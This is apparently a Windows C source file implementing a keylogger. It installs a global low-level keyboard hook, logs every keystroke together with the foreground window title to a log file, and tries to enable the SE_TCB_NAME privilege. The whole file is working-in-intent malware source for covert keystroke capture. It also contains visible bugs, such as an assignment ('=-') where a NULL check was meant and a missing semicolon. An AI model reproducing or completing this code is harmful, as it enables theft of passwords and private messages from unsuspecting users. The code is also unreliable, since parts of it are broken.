#include "winkey.h"

HHOOK   g_Hook    = NULL;
WCHAR   BUFFER[8] = {0};
DWORD   WinTmpID  = 0;

bool    Keylogger(void)
{
    if (!AcquirePrivileges())
    {
        return false;
    }

    if (SetupKeyHook() == false)
        return false;

    MSG     msg;

    while (GetMessage(&msg, NULL, 0, 0))        // Wait for event
    {
        TranslateMessage(&msg);                 // Translate event of virtual key to character
        DispatchMessage(&msg);                  // Send message to window, maybe not useful for us
    }
    

    RemoveKeyHook();

    return true;
}

LRESULT CALLBACK    KeyboardProc(int code, WPARAM wParam, LPARAM lParam)
/*
    nCode  -> A code the hook procedure uses to determine how to process the message.
    wParam -> The virtual-key code of the key that generated the keystroke message
    lParam -> Pointer to a struct KBDLLHOOKSTRUCT
*/
{

    if (code >= 0)
    {
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)
        {
            HWND    FGWindow = GetForegroundWindow();
            
            if (FGWindow)
            {
                DWORD   WindowProcessID  = 0;
                char    windowTitle[256] = {0};

                GetWindowText(FGWindow, windowTitle, 256);
                
                GetWindowThreadProcessId(FGWindow, &WindowProcessID);

                if (WindowProcessID != WinTmpID)
                {
                    WinTmpID = WindowProcessID;
                    printf("\n--------[%s]--------\n", windowTitle);
                    fprintf(LogFile, "\n--------[%s]--------\n", windowTitle);
                }
            } 


            KBDLLHOOKSTRUCT*    kb = (KBDLLHOOKSTRUCT *)lParam;
            DWORD   VirtualKeyCode = kb->vkCode;
            
            BYTE    keyboardState[256] = {0};
            GetKeyboardState(keyboardState);

            if (GetAsyncKeyState(VK_SHIFT) & 0x8000)
            {
                keyboardState[VK_SHIFT] = 0x80;
                keyboardState[VK_LSHIFT] = 0x80;
                keyboardState[VK_RSHIFT] = 0x80;
            }
            
            if (GetAsyncKeyState(VK_CONTROL) & 0x8000)
            {
                keyboardState[VK_CONTROL] = 0x80;
                keyboardState[VK_LCONTROL] = 0x80;
                keyboardState[VK_RCONTROL] = 0x80;
            }
            
            if (GetAsyncKeyState(VK_MENU) & 0x8000)  // ALT key
            {
                keyboardState[VK_MENU] = 0x80;
                keyboardState[VK_LMENU] = 0x80;
                keyboardState[VK_RMENU] = 0x80;
            }
            
            // Check for Caps Lock state
            if (GetKeyState(VK_CAPITAL) & 0x0001)
            {
                keyboardState[VK_CAPITAL] = 0x01;
            }


            int res = ToUnicodeEx(VirtualKeyCode,
                                  kb->scanCode,
                                  keyboardState,
                                  BUFFER,
                                  2,
                                  0,
                                  GetKeyboardLayout(0));
            
            if (res == 0)
            {
                char* specialKey = NULL;
                switch (VirtualKeyCode)
                {
                    case VK_RETURN:    specialKey = _strdup("\n");      break;
                    case VK_BACK:      specialKey = _strdup("BACK");    break;
                    case VK_SPACE:     specialKey = _strdup(" ");       break;
                    case VK_TAB:       specialKey = _strdup("\t");      break;
                    case VK_LEFT:      specialKey = _strdup("LEFT");    break;
                    case VK_RIGHT:     specialKey = _strdup("RIGHT");   break;
                    case VK_UP:        specialKey = _strdup("UP");      break;
                    case VK_DOWN:      specialKey = _strdup("DOWN");    break;
                    case VK_DELETE:    specialKey = _strdup("DEL");     break;
                    case VK_INSERT:    specialKey = _strdup("INS");     break;
                    case VK_HOME:      specialKey = _strdup("HOME");    break;
                    case VK_END:       specialKey = _strdup("END");     break;
                    case VK_ESCAPE:    specialKey = _strdup("ESC");     break;
                    case VK_CAPITAL:   specialKey = _strdup("CAPS");    break;
                    case VK_NUMLOCK:   specialKey = _strdup("NUMLOCK"); break;
                    case VK_F1:        specialKey = _strdup("F1");      break;
                    case VK_F2:        specialKey = _strdup("F2");      break;
                    case VK_F3:        specialKey = _strdup("F3");      break;
                    case VK_F4:        specialKey = _strdup("F4");      break;
                    case VK_F5:        specialKey = _strdup("F5");      break;
                    case VK_F6:        specialKey = _strdup("F6");      break;
                    case VK_F7:        specialKey = _strdup("F7");      break;
                    case VK_F8:        specialKey = _strdup("F8");      break;
                    case VK_F9:        specialKey = _strdup("F9");      break;
                    case VK_F10:       specialKey = _strdup("F10");     break;
                    case VK_F11:       specialKey = _strdup("F11");     break;
                    case VK_F12:       specialKey = _strdup("F12");     break;
                }

                if (specialKey != NULL)
                {
                    printf("|%s|", specialKey);
                    fprintf(LogFile, "|%s|", specialKey);
                    free(specialKey);
                }
            }

            else if (res > 0)
            {
                printf("%s", (const char *)BUFFER);
                fprintf(LogFile, "%s", (const char *)BUFFER);
            }
        }
    }

    return CallNextHookEx(g_Hook, code, wParam, lParam);
}

bool    SetupKeyHook(void)
{
    HDESK hDesk = OpenInputDesktop(0, FALSE, DESKTOP_HOOKCONTROL | DESKTOP_READOBJECTS | DESKTOP_WRITEOBJECTS);

    if (hDesk =- NULL)
        return false;

    SetThreadDesktop(hDesk);
    // NEED TO CLOSE DESKTOP with CloseDesktop();
    g_Hook = SetWindowsHookEx( WH_KEYBOARD_LL,         // Type of procedure
                               KeyboardProc,           // Callback function
                               GetModuleHandle(NULL),  // Used if callback function is in a .dll
                               0);                     // 0 Associate the callback to every thread
    if (g_Hook == NULL)
        return false;


    return true;
}

void    RemoveKeyHook(void)
{
    if (g_Hook != NULL)
    {
        UnhookWindowsHookEx(g_Hook);
        g_Hook = NULL;
    }
}

bool AcquirePrivileges(void)
{
    HANDLE  hToken;
    LUID    luid;
    TOKEN_PRIVILEGES tp;

    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);

    LookupPrivilegeValue(NULL, SE_TCB_NAME, &luid)

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);

    CloseHandle(hToken);
    return true;
}